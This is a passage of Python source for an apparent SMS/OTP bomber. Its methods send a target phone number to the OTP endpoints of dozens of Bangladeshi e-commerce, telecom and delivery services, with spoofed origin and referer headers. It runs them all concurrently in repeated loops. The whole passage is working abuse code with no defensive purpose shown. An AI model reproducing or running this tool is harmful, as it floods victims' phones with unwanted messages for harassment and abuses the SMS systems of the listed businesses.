        return requests.post(url, json=data, headers=headers, timeout=3)

    def daraz_api(self):
        url = "https://api.daraz.com.bd/rest/sendOtp"
        data = {"mobile": self.clean}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://www.daraz.com.bd", "referer": "https://www.daraz.com.bd/", "user-agent": self.headers["User-Agent"]}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def chaldal_api(self):
        url = "https://api.chaldal.com/api/v1/otp/send"
        data = {"phone": self.clean}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://chaldal.com", "referer": "https://chaldal.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def foodpanda_api(self):
        num = self.clean[-10:]
        url = "https://www.foodpanda.com.bd/api/v1/customer/otp"
        data = {"phone_number": num, "country_code": "+880"}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://www.foodpanda.com.bd", "referer": "https://www.foodpanda.com.bd/", "user-agent": self.headers["User-Agent"]}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def shopup_api(self):
        url = "https://api.shopup.com.bd/api/v2/auth/send-otp"
        data = {"phone": self.plus_880}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://shopup.com.bd", "referer": "https://shopup.com.bd/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def get_all_apis(self):
        return [
            (self.amarbay_api, "Amarbay"), (self.offbeat_bd_api, "Offbeat BD"),
            (self.kirei_bd_api, "Kirei BD"), (self.choice_legacy_api, "Choice Legacy"),
            (self.skin_care_shop_api, "Skin Care Shop"), (self.klassy_bd_api, "Klassy BD"),
            (self.chardike_api, "Chardike"), (self.khaas_food_api, "Khaas Food"),
            (self.paikaree_api, "Paikaree"), (self.meena_bazar_api, "Meena Bazar"),
            (self.shwapno_api, "Shwapno"), (self.medeasy_api, "Medeasy Health"),
            (self.zipper_bd_api, "Zipper BD"), (self.pcb_store_api, "PCB Store"),
            (self.camera_bazar_api, "Camera Bazar"), (self.diamond_world_api, "Diamond World"),
            (self.virgo_bd_api, "Virgo BD"), (self.rang_bd_api, "Rang Bangladesh"),
            (self.gentle_park_api, "Gentle Park"), (self.sailor_api, "Sailor"),
            (self.wafilife_api, "Wafilife"), (self.pbs_api, "PBS"),
            (self.nexthand_api, "Nexthand"), (self.swap_api, "Swap"),
            (self.sumash_tech_api, "Sumash Tech"), (self.pickaboo_api, "Pickaboo"),
            (self.apple_gadgets_api, "Apple Gadgets BD"), (self.win2gain_api, "Win2Gain"),
            (self.osudpotro_api, "Osudpotro"), (self.english_moja_api, "English Moja"),
            (self.roots_forget_api, "Roots Edu Forget"), (self.roots_api, "Roots Edu"),
            (self.hishabee_api, "Hishabee"), (self.ieducation_api, "IEducation"),
            (self.pathao_api, "Pathao"), (self.apex_api, "Apex"),
            (self.acs_api, "ACS"), (self.airtel_api, "Airtel"),
            (self.robi_api, "Robi"), (self.gp_api, "Grameenphone"),
            (self.bioscope_api, "Bioscope"), (self.paperfly_api, "Paperfly"),
            (self.rokomari_api, "Rokomari"), (self.lazz_pharma_api, "Lazz Pharma"),
            (self.redx_api, "RedX"), (self.shikho_api, "Shikho"),
            (self.bd89_api, "BD89"), (self.ghoori_api, "Ghoori Learning"),
            (self.fundesh_api, "Fundesh"), (self.chorki_api, "Chorki"),
            (self.deepto_api, "Deepto Play"), (self.mojaru_api, "Mojaru"),
            (self.bohubrihi_api, "Bohubrihi"), (self.timezone_api, "Timezone BD"),
            (self.ostad_api, "Ostad App"), (self.aladdin_api, "Aladdin BD"),
            (self.daraz_api, "Daraz"), (self.chaldal_api, "Chaldal"),
            (self.foodpanda_api, "Foodpanda"), (self.shopup_api, "ShopUp"),
            (self.robi_new_api, "Robi Official New"), (self.airtel_new_api, "Airtel Official New"),
            (self.grameenphone_api, "Grameenphone Official"), (self.carrybee_api, "Carrybee"),
            (self.sundarban_courier_api, "Sundarban Courier"), (self.win2gain_new_api, "Win2Gain New"),
        ]

    def run_batch(self, batch_num):
        apis = self.get_all_apis()
        batch_success = 0
        batch_fail = 0
        
        with ThreadPoolExecutor(max_workers=self.max_workers) as executor:
            futures = {executor.submit(self.run_api, api, name): name for api, name in apis}
            for future in as_completed(futures):
                if future.result():
                    batch_success += 1
                else:
                    batch_fail += 1
        
        return batch_success, batch_fail

    def run_all(self):
        for i in range(self.loop_count):
            success, fail = self.run_batch(i+1)
            self.success_count += success
            self.fail_count += fail
            
            if i < self.loop_count - 1:
                time.sleep(0.5)
        
        return self.success_count, self.fail_count
